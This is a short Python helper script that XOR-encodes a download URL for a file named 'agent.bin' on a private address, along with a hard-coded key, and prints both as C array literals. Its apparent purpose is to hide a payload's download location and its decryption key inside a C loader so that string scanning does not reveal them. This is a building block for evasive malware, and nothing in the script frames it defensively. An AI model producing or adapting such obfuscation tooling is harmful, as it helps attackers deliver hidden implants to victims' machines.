def enc_wstr(s, k):
    out = [f"0x{(ord(c) ^ k):04X}" for c in s]
    out.append("0x0000")
    return ", ".join(out)

def enc_bytes(b, k):
    return ", ".join(f"0x{(x ^ k):02X}" for x in b)

url = "http://192.168.0.104:2222/agent.bin"
key = b"Sup333RStr0ngK333y"
k = 0x5A

print("static const wchar_t enc_url[] = {")
print(enc_wstr(url, k))
print("};")
print()
print("static const unsigned char k[] = {")
print(enc_bytes(key, k))
print("};")